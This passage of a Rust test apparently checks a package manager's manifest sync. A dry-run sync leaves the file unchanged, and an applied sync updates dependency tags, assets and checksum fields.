sha256 = "{old_digest}"
"#
    );
    fs::write(&manifest_path, &before).expect("write member manifest");
    assert_eq!(ops::sync(root, true).expect("check sync").mismatches.len(), 2);
    assert_eq!(fs::read_to_string(&manifest_path).expect("read manifest"), before);

    ops::sync(root, false).expect("apply sync");
    let manifest = Manifest::load(&manifest_path).expect("read synchronized manifest");
    let archive = &manifest.dependencies["archive"];
    assert_eq!(archive.tag.as_deref(), Some("v2.0.0"));
    assert_eq!(archive.asset.as_deref(), Some("v2.zip"));
    assert_eq!(archive.sha256, None);
    assert_eq!(archive.checksums, None);
    assert_eq!(archive.subpath.as_deref(), Some("src"));
    let bundle = &manifest.dependencies["bundle"];
    assert_eq!(bundle.tag.as_deref(), Some("v2.0.0"));
    assert_eq!(bundle.asset, None);
    assert_eq!(bundle.sha256, None);
    assert_eq!(bundle.assets, BTreeMap::from([("a.luau".to_owned(), String::new())]));
    assert_eq!(bundle.checksums.as_deref(), Some("v2-checksums.txt"));
    assert_eq!(ops::sync(root, false).expect("sync again").updated_files, Vec::<String>::new());
}
